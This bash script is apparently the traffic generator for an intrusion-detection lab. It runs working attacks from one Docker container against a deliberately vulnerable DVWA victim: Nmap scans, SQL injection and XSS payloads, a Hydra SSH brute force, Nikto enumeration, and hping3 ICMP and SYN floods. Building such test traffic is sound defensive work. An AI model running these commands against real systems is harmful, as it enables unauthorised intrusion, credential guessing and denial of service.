#!/usr/bin/env bash
# SentinelNet Attack Simulation Script (LAB USE ONLY)
# Executes a ~45s sequence of simulated attacks from the attacker container
# against the internal Docker victim container (172.28.0.20).

set -euo pipefail

if [ -f .env ]; then
    set -a
    # shellcheck disable=SC1091
    source .env
    set +a
fi

VICTIM_IP="${VICTIM_IP:-172.28.0.20}"
SSH_USER="${VICTIM_SSH_USER:-victimuser}"
ATTACKER_SVC="attacker"
CURL_OPTS="--connect-timeout 2 --max-time 3"

echo "========================================================================"
echo " SentinelNet Lab Attack Simulation (Target: ${VICTIM_IP})"
echo "========================================================================"

echo ""
echo "[1/6] Running Nmap SYN port scan..."
docker compose exec -T "$ATTACKER_SVC" \
    nmap -sS -Pn -T4 -p 20-100,443,3306,8080 "$VICTIM_IP" || true

echo ""
echo "[2/6] Running HTTP SQL Injection & XSS attacks against DVWA..."
docker compose exec -T "$ATTACKER_SVC" bash -c "
    COOKIE_JAR=/tmp/dvwa_cookies.txt
    rm -f \$COOKIE_JAR
    TOKEN=\$(curl -s ${CURL_OPTS} -c \$COOKIE_JAR http://${VICTIM_IP}/login.php | grep -oP \"name=['\\\"]user_token['\\\"] value=['\\\"]\\K[^'\\\"]+\" || true)
    curl -s ${CURL_OPTS} -L -b \$COOKIE_JAR -c \$COOKIE_JAR -X POST \
        -d \"username=admin&password=password&Login=Login&user_token=\${TOKEN}\" \
        http://${VICTIM_IP}/login.php >/dev/null || true
    curl -s ${CURL_OPTS} -b \$COOKIE_JAR -c \$COOKIE_JAR -X POST \
        -d \"security=low&seclev_submit=Submit&user_token=\${TOKEN}\" \
        http://${VICTIM_IP}/security.php >/dev/null || true

    # SQL Injection payloads
    curl -s ${CURL_OPTS} -b \$COOKIE_JAR \"http://${VICTIM_IP}/vulnerabilities/sqli/?id=1%27+OR+%271%27%3D%271&Submit=Submit\" >/dev/null || true
    curl -s ${CURL_OPTS} -b \$COOKIE_JAR \"http://${VICTIM_IP}/vulnerabilities/sqli/?id=1+UNION+SELECT+null,version()--+-&Submit=Submit\" >/dev/null || true

    # XSS payloads
    curl -s ${CURL_OPTS} -b \$COOKIE_JAR \"http://${VICTIM_IP}/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C/script%3E\" >/dev/null || true
    curl -s ${CURL_OPTS} -b \$COOKIE_JAR \"http://${VICTIM_IP}/vulnerabilities/xss_r/?name=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E\" >/dev/null || true
    rm -f \$COOKIE_JAR
" || true

echo ""
echo "[3/6] Running SSH Brute Force with Hydra..."
docker compose exec -T "$ATTACKER_SVC" \
    timeout 12 hydra -l "$SSH_USER" -P /opt/wordlists/ssh_pass.txt -t 6 -f "ssh://${VICTIM_IP}" >/dev/null 2>&1 || true

echo ""
echo "[4/6] Running Directory Enumeration (User-Agents, 404 burst, Nikto)..."
docker compose exec -T "$ATTACKER_SVC" bash -c "
    curl -s ${CURL_OPTS} -o /dev/null -A 'Nikto/2.5.0' http://${VICTIM_IP}/ || true
    curl -s ${CURL_OPTS} -o /dev/null -A 'Gobuster/3.6' http://${VICTIM_IP}/admin || true
    for i in \$(seq 1 15); do
        curl -s ${CURL_OPTS} -o /dev/null http://${VICTIM_IP}/sentinelnet_enum_probe_\${i} || break
    done
    timeout 10 nikto -h http://${VICTIM_IP} -maxtime 8s -Tuning 1 >/dev/null 2>&1 || true
" || true

echo ""
echo "[5/6] Running ICMP Flood with hping3 (60 packets)..."
docker compose exec -T "$ATTACKER_SVC" \
    hping3 -1 -i u10000 -c 60 "$VICTIM_IP" >/dev/null 2>&1 || true

echo ""
echo "[6/6] Running TCP SYN Flood with hping3 (150 packets on port 80)..."
docker compose exec -T "$ATTACKER_SVC" \
    hping3 -S -p 80 -i u5000 -c 150 "$VICTIM_IP" >/dev/null 2>&1 || true

echo ""
echo "========================================================================"
echo " Attack simulation complete."
echo "========================================================================"
